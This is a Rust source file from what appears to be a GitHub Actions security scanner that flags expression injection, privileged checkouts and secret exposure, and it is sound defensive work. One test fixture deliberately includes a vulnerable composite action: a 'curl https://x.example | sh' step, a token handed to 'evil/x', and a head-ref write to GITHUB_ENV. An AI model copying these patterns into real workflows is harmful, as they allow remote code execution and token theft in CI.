mod context;
mod cross_workflow;
mod expr;
mod external_artifacts;
mod injection;
pub(crate) mod oidc;
mod permissions;
mod shell;
mod supply_chain;
mod triggers;

use std::path::PathBuf;
use std::sync::OnceLock;
use yaml_rust2::Yaml;
use yaml_rust2::yaml::Hash;

use crate::scanner::{UsesRef, parse_uses};
use context::{Context, Group, Unit};
use expr::EnvScope;

// ─── Finding types ───────────────────────────────────────────────────────────

/// The policy check a finding belongs to. Set where the finding is created, so
/// suppressions and per-action levels never depend on the wording of a title.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub(crate) enum Check {
    ExpressionInjection,
    Permissions,
    SecretExposure,
    PrivilegedTriggers,
    GithubEnvWrites,
    SecretsInherit,
    ContainsBypass,
    PersistCredentials,
    Typosquatting,
    UntrustedSources,
    CrossWorkflow,
    Oidc,
    ExternalArtifacts,
    Reachability,
    Signatures,
    FreshCommit,
    TagAgeGap,
    RepoReputation,
    RecentRepo,
    Transitive,
    HiddenExecution,
    SlsaAttestation,
}

impl Check {
    pub(crate) const ALL: &[Self] = &[
        Self::ExpressionInjection,
        Self::Permissions,
        Self::SecretExposure,
        Self::PrivilegedTriggers,
        Self::GithubEnvWrites,
        Self::SecretsInherit,
        Self::ContainsBypass,
        Self::PersistCredentials,
        Self::Typosquatting,
        Self::UntrustedSources,
        Self::CrossWorkflow,
        Self::Oidc,
        Self::ExternalArtifacts,
        Self::Reachability,
        Self::Signatures,
        Self::FreshCommit,
        Self::TagAgeGap,
        Self::RepoReputation,
        Self::RecentRepo,
        Self::Transitive,
        Self::HiddenExecution,
        Self::SlsaAttestation,
    ];

    /// Name used in `.hasp.yml` and on the IPC wire.
    pub(crate) const fn name(self) -> &'static str {
        match self {
            Self::ExpressionInjection => "expression-injection",
            Self::Permissions => "permissions",
            Self::SecretExposure => "secret-exposure",
            Self::PrivilegedTriggers => "privileged-triggers",
            Self::GithubEnvWrites => "github-env-writes",
            Self::SecretsInherit => "secrets-inherit",
            Self::ContainsBypass => "contains-bypass",
            Self::PersistCredentials => "persist-credentials",
            Self::Typosquatting => "typosquatting",
            Self::UntrustedSources => "untrusted-sources",
            Self::CrossWorkflow => "cross-workflow",
            Self::Oidc => "oidc",
            Self::ExternalArtifacts => "external-artifacts",
            Self::Reachability => "reachability",
            Self::Signatures => "signatures",
            Self::FreshCommit => "fresh-commit",
            Self::TagAgeGap => "tag-age-gap",
            Self::RepoReputation => "repo-reputation",
            Self::RecentRepo => "recent-repo",
            Self::Transitive => "transitive",
            Self::HiddenExecution => "hidden-execution",
            Self::SlsaAttestation => "slsa-attestation",
        }
    }

    pub(crate) fn from_name(name: &str) -> Option<Self> {
        Self::ALL.iter().copied().find(|c| c.name() == name)
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct AuditFinding {
    pub(crate) check: Check,
    /// `owner/repo[/path]` of the action the finding is about, if any.
    pub(crate) target: Option<String>,
    pub(crate) file: PathBuf,
    pub(crate) severity: Severity,
    pub(crate) title: String,
    pub(crate) detail: String,
    pub(crate) is_warning: bool,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub(crate) enum Severity {
    Critical,
    High,
    Medium,
}

impl std::fmt::Display for Severity {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::Critical => write!(f, "CRIT"),
            Self::High => write!(f, "HIGH"),
            Self::Medium => write!(f, "MED"),
        }
    }
}

// ─── Data lists loaded from external files (embedded at compile time) ────────

pub(super) fn lines(text: &str) -> Vec<&str> {
    text.lines().filter(|l| !l.is_empty()).collect()
}

pub(super) fn injectable_contexts() -> &'static [&'static str] {
    static DATA: OnceLock<Vec<&str>> = OnceLock::new();
    DATA.get_or_init(|| lines(include_str!("../../data/injectable_contexts.txt")))
}

fn trusted_owners() -> &'static [String] {
    static DATA: OnceLock<Vec<String>> = OnceLock::new();
    DATA.get_or_init(|| {
        include_str!("../../data/trusted_owners.txt")
            .lines()
            .filter(|l| !l.is_empty())
            .map(str::to_lowercase)
            .collect()
    })
}

/// Attacker-controlled expressions used in privileged `actions/checkout` inputs.
fn attacker_ref_patterns() -> &'static [&'static str] {
    static DATA: OnceLock<Vec<&str>> = OnceLock::new();
    DATA.get_or_init(|| lines(include_str!("../../data/attacker_ref_patterns.txt")))
}

fn attacker_repository_patterns() -> &'static [&'static str] {
    static DATA: OnceLock<Vec<&str>> = OnceLock::new();
    DATA.get_or_init(|| lines(include_str!("../../data/attacker_repository_patterns.txt")))
}

/// Lowercase, like the names they are compared with.
fn popular_actions() -> &'static [String] {
    static DATA: OnceLock<Vec<String>> = OnceLock::new();
    DATA.get_or_init(|| {
        lines(include_str!("../../data/popular_actions.txt"))
            .into_iter()
            .map(str::to_lowercase)
            .collect()
    })
}

pub(super) fn privileged_actions() -> &'static [String] {
    static DATA: OnceLock<Vec<String>> = OnceLock::new();
    DATA.get_or_init(|| {
        include_str!("../../data/privileged_actions.txt")
            .lines()
            .filter(|l| !l.is_empty())
            .map(str::to_lowercase)
            .collect()
    })
}

pub(super) fn privileged_action_keywords() -> &'static [String] {
    static DATA: OnceLock<Vec<String>> = OnceLock::new();
    DATA.get_or_init(|| {
        include_str!("../../data/privileged_action_keywords.txt")
            .lines()
            .filter(|l| !l.is_empty())
            .map(str::to_lowercase)
            .collect()
    })
}

pub(super) fn high_impact_secret_hints() -> &'static [&'static str] {
    static DATA: OnceLock<Vec<&str>> = OnceLock::new();
    DATA.get_or_init(|| lines(include_str!("../../data/high_impact_secret_hints.txt")))
}

// ─── Cached YAML key accessors (avoid repeated heap allocation) ──────────────

macro_rules! yaml_key {
    ($fn_name:ident, $key:expr) => {
        pub(super) fn $fn_name() -> &'static Yaml {
            static K: OnceLock<Yaml> = OnceLock::new();
            K.get_or_init(|| Yaml::String($key.to_string()))
        }
    };
}

yaml_key!(key_jobs, "jobs");
yaml_key!(key_steps, "steps");
yaml_key!(key_uses, "uses");
yaml_key!(key_env, "env");
yaml_key!(key_name, "name");
yaml_key!(key_with, "with");
yaml_key!(key_run, "run");
yaml_key!(key_if, "if");
yaml_key!(key_permissions, "permissions");
yaml_key!(key_secrets, "secrets");
yaml_key!(key_ref, "ref");
yaml_key!(key_repository, "repository");
yaml_key!(key_persist_credentials, "persist-credentials");
yaml_key!(key_on, "on");
yaml_key!(key_runs, "runs");

// ─── Shared expression finder ────────────────────────────────────────────────

pub(super) fn find_expressions(text: &str) -> Vec<&str> {
    let bytes = text.as_bytes();
    let mut exprs = Vec::new();
    let mut cursor = 0;
    while let Some(rel) = text[cursor..].find("${{") {
        let abs = cursor + rel + 3;
        // Find the closing `}}`, skipping any `}}` that appears inside a quoted
        // string literal — otherwise `${{ '}}' == github.event.issue.title }}`
        // truncates at the literal and the real context is never scanned.
        let mut pos = abs;
        let mut quote: Option<u8> = None;
        let mut close: Option<usize> = None;
        while pos < bytes.len() {
            let byte = bytes[pos];
            match quote {
                Some(open) => {
                    if byte == open {
                        quote = None;
                    }
                }
                None => {
                    if byte == b'\'' || byte == b'"' {
                        quote = Some(byte);
                    } else if byte == b'}' && pos + 1 < bytes.len() && bytes[pos + 1] == b'}' {
                        close = Some(pos);
                        break;
                    }
                }
            }
            pos += 1;
        }
        match close {
            Some(end) => {
                exprs.push(&text[abs..end]);
                cursor = end + 2;
            }
            None => break,
        }
    }
    exprs
}

/// True when a `uses:` value references `actions/checkout`, in any spelling
/// GitHub accepts, but not `actions/checkout-helper`.
fn is_checkout_action(uses: &str) -> bool {
    matches!(parse_uses(uses), UsesRef::Remote(action) if action.is_repo("actions/checkout"))
}

fn step_name(step: &Hash) -> &str {
    step.get(key_name())
        .and_then(Yaml::as_str)
        .unwrap_or("<unnamed step>")
}

// ─── Run dispatcher ──────────────────────────────────────────────────────────

/// Run every static check that needs only the scanned files. The one entry
/// point for scan, tree and replay, so they cannot drift apart. `actions` are
/// local composite/docker `action.yml` documents.
pub(crate) fn run(
    docs: &[(PathBuf, Yaml)],
    refs: &[crate::scanner::ActionRef],
    actions: &[(PathBuf, Yaml)],
    checks: &crate::policy::CheckConfig,
    trust: &TrustLists,
) -> Vec<AuditFinding> {
    let context = Context::new(docs, actions);
    let mut findings = Vec::new();
    for unit in &context.units {
        if !unit.is_action && !checks.permissions.is_off() {
            permissions::check_permissions(unit, &mut findings, checks.permissions);
        }
        if !checks.secrets_inherit.is_off() {
            permissions::check_secrets_inherit(unit, &mut findings, checks.secrets_inherit);
        }
        if !checks.secret_exposure.is_off() {
            supply_chain::check_secret_exposure(unit, &mut findings, checks.secret_exposure, trust);
        }
        // Steps of a composite action run in its caller's job, so they get the
        // same checks as a workflow's own steps.
        let workflow_env = EnvScope::new(None, unit.map.get(key_env()));
        for group in &unit.groups {
            let env = EnvScope::new(Some(&workflow_env), group.map.get(key_env()));
            check_steps(unit, group, &env, &mut findings, checks);
        }
    }
    if !checks.untrusted_sources.is_off() {
        supply_chain::check_untrusted_sources(refs, &mut findings, checks.untrusted_sources, trust);
    }
    if !checks.typosquatting.is_off() {
        supply_chain::check_typosquatting(refs, &mut findings, checks.typosquatting);
    }
    if !checks.cross_workflow.is_off() {
        cross_workflow::run(&context, &mut findings, checks.cross_workflow);
    }
    // Sort by severity: Critical < High < Medium (ascending order)
    // Severity derives Ord based on declaration order: Critical=0, High=1, Medium=2
    findings.sort_by_key(|f| f.severity);
    findings
}

/// Checks that look at one job or composite action at a time.
fn check_steps(
    unit: &Unit<'_>,
    group: &Group<'_>,
    env: &EnvScope<'_>,
    findings: &mut Vec<AuditFinding>,
    checks: &crate::policy::CheckConfig,
) {
    if !checks.expression_injection.is_off() {
        injection::check_job_inputs(unit.file, group, findings, checks.expression_injection);
    }
    if !checks.contains_bypass.is_off() {
        triggers::check_unsound_contains(
            unit.file,
            group.map,
            env,
            findings,
            checks.contains_bypass,
        );
    }
    let contributor_reachable = unit.triggers.iter().any(|t| t.is_contributor_reachable());
    for (_, step) in group.steps() {
        let env = EnvScope::new(Some(env), step.get(key_env()));
        if !checks.expression_injection.is_off() {
            injection::check_step(unit.file, step, &env, findings, checks.expression_injection);
        }
        if !checks.github_env_writes.is_off() {
            injection::check_github_env_writes(
                unit.file,
                step,
                &env,
                findings,
                checks.github_env_writes,
            );
        }
        if !checks.privileged_triggers.is_off() {
            triggers::check_privileged_checkout(
                unit,
                step,
                &env,
                findings,
                checks.privileged_triggers,
            );
        }
        if !checks.contains_bypass.is_off() {
            triggers::check_unsound_contains(
                unit.file,
                step,
                &env,
                findings,
                checks.contains_bypass,
            );
        }
        if !checks.persist_credentials.is_off() {
            permissions::check_checkout_persist_credentials(
                unit.file,
                step,
                findings,
                checks.persist_credentials,
            );
        }
        if !checks.external_artifacts.is_off()
            && let Some(run) = step.get(key_run()).and_then(Yaml::as_str)
        {
            external_artifacts::check_run_block(
                unit.file,
                run,
                contributor_reachable,
                group.can_write,
                findings,
                checks.external_artifacts.is_warn(),
            );
        }
    }
}

// ─── Trust lists ─────────────────────────────────────────────────────────────

/// Owners, actions and secret names with special trust meaning, after applying
/// the policy's `trust:` section to the built-in lists. All entries lowercase.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct TrustLists {
    pub(crate) owners: Vec<String>,
    pub(crate) privileged_actions: Vec<String>,
    pub(crate) high_impact_secrets: Vec<String>,
}

impl TrustLists {
    pub(crate) fn builtin() -> Self {
        Self {
            owners: trusted_owners().to_vec(),
            privileged_actions: privileged_actions().to_vec(),
            high_impact_secrets: high_impact_secret_hints()
                .iter()
                .map(|hint| hint.to_lowercase())
                .collect(),
        }
    }

    pub(crate) fn is_trusted_owner(&self, owner: &str) -> bool {
        self.owners.contains(&owner.to_lowercase())
    }

    pub(crate) fn is_privileged_action(&self, owner: &str, repo: &str, path: Option<&str>) -> bool {
        let mut target = format!("{}/{}", owner.to_lowercase(), repo.to_lowercase());
        if let Some(path) = path {
            target.push('/');
            target.push_str(&path.to_lowercase());
        }
        // Whole words only, so `sign` does not match `auto-assign`.
        self.privileged_actions.contains(&target)
            || privileged_action_keywords().iter().any(|keyword| {
                target.match_indices(keyword.as_str()).any(|(start, _)| {
                    let is_part = |c: char| c.is_ascii_alphanumeric();
                    !target[..start].ends_with(is_part)
                        && !target[start + keyword.len()..].starts_with(is_part)
                })
            })
    }

    /// A hint counts at either end of a word: `DOCKERHUB_TOKEN` and `GHPAT` are
    /// high-impact, `DISPATCH_ID` is not.
    pub(crate) fn is_high_impact_secret(&self, name: &str) -> bool {
        let lower = name.to_lowercase();
        self.high_impact_secrets.iter().any(|hint| {
            lower.match_indices(hint.as_str()).any(|(start, _)| {
                let is_part = |c: char| c.is_ascii_alphanumeric();
                !lower[..start].ends_with(is_part)
                    || !lower[start + hint.len()..].starts_with(is_part)
            })
        })
    }
}

// ─── Tests ───────────────────────────────────────────────────────────────────

/// Shared test helpers used by submodule tests.
#[cfg(test)]
#[allow(clippy::unwrap_used)]
pub(super) mod tests_common {
    pub(crate) use super::AuditFinding;
    use super::*;
    use crate::scanner::{ActionRef, RefKind};
    use std::path::PathBuf;
    use yaml_rust2::YamlLoader;

    pub(crate) fn run_audit(src: &str) -> Vec<AuditFinding> {
        let doc = YamlLoader::load_from_str(src).unwrap().remove(0);
        run(
            &[(PathBuf::from("workflow.yml"), doc)],
            &[],
            &[],
            &crate::policy::CheckConfig::default(),
            &TrustLists::builtin(),
        )
    }

    /// Audit a repository given as path and source; `action.yml` files are
    /// actions, the rest workflows.
    pub(crate) fn run_files(files: &[(&str, &str)]) -> Vec<AuditFinding> {
        let (actions, workflows): (Vec<_>, Vec<_>) = files
            .iter()
            .map(|(path, src)| {
                let doc = YamlLoader::load_from_str(src).unwrap().remove(0);
                (PathBuf::from(path), doc)
            })
            .partition(|(path, _)| path.ends_with("action.yml"));
        run(
            &workflows,
            &[],
            &actions,
            &crate::policy::CheckConfig::default(),
            &TrustLists::builtin(),
        )
    }

    /// Findings of one check for a job with these steps (a YAML list), with
    /// nothing else to report.
    pub(crate) fn check_step(check: Check, on: &str, steps: &str) -> Vec<AuditFinding> {
        let mut findings = run_audit(&format!(
            "on: {on}\npermissions: {{}}\njobs:\n  a:\n    runs-on: x\n    steps:\n{steps}\n"
        ));
        findings.retain(|finding| finding.check == check);
        findings
    }

    pub(crate) fn action_ref(owner: &str, repo: &str) -> ActionRef {
        ActionRef {
            file: PathBuf::from("workflow.yml"),
            owner: owner.to_string(),
            repo: repo.to_string(),
            path: None,
            ref_str: "0123456789012345678901234567890123456789".to_string(),
            ref_kind: RefKind::FullSha,
            comment_version: None,
        }
    }
}

#[cfg(test)]
mod tests {
    use super::tests_common::run_files;
    use super::{Check, Severity, TrustLists};

    #[test]
    fn privileged_action_keywords_match_whole_words() {
        let trust = TrustLists::builtin();
        for (owner, repo, expected) in [
            ("a", "sign-image", true),
            ("a", "ghcr_login", true),
            ("aquasecurity", "tfsec-action", true),
            ("goreleaser", "goreleaser-action", true),
            ("easingthemes", "SSH-Deploy", true),
            ("pozil", "auto-assign-issue", false),
            ("a", "design-lint", false),
            ("a", "authors", false),
        ] {
            assert_eq!(
                trust.is_privileged_action(owner, repo, None),
                expected,
                "{owner}/{repo}"
            );
        }
    }

    #[test]
    fn secret_hints_match_at_either_end_of_a_word() {
        let trust = TrustLists::builtin();
        for (name, expected) in [
            ("NPM_TOKEN", true),
            ("NPMTOKEN", true),
            ("DOCKERHUB_USER", true),
            ("GHPAT", true),
            ("DISPATCH_ID", false),
            ("CODECOV_TOKEN", false),
        ] {
            assert_eq!(trust.is_high_impact_secret(name), expected, "{name}");
        }
    }

    #[test]
    fn composite_steps_get_every_step_check() {
        let findings = run_files(&[
            (
                "/r/.github/workflows/w.yml",
                "on: pull_request_target\npermissions: {}\njobs:\n  a:\n    steps:\n      - uses: ./.github/actions/c\n",
            ),
            (
                "/r/.github/actions/c/action.yml",
                "runs:\n  using: composite\n  steps:\n    - uses: actions/checkout@v4\n      with: {ref: '${{ github.event.pull_request.head.sha }}'}\n    - run: echo \"X=${{ github.head_ref }}\" >> \"${GITHUB_ENV}\"\n    - uses: evil/x@v1\n      env: {T: '${{ github.token }}'}\n    - if: contains(github.event.comment.body, 'x')\n      run: curl https://x.example | sh\n",
            ),
        ]);
        for (check, severity) in [
            (Check::PrivilegedTriggers, Severity::Critical),
            (Check::PersistCredentials, Severity::Medium),
            (Check::ExpressionInjection, Severity::Critical),
            (Check::GithubEnvWrites, Severity::Critical),
            (Check::SecretExposure, Severity::High),
            (Check::ContainsBypass, Severity::High),
            // The token is read-only, but a pull request can start this.
            (Check::ExternalArtifacts, Severity::High),
        ] {
            assert!(
                findings.iter().any(|f| f.check == check
                    && f.severity == severity
                    && f.file.ends_with("action.yml")),
                "{check:?}: {findings:#?}"
            );
        }
    }
}
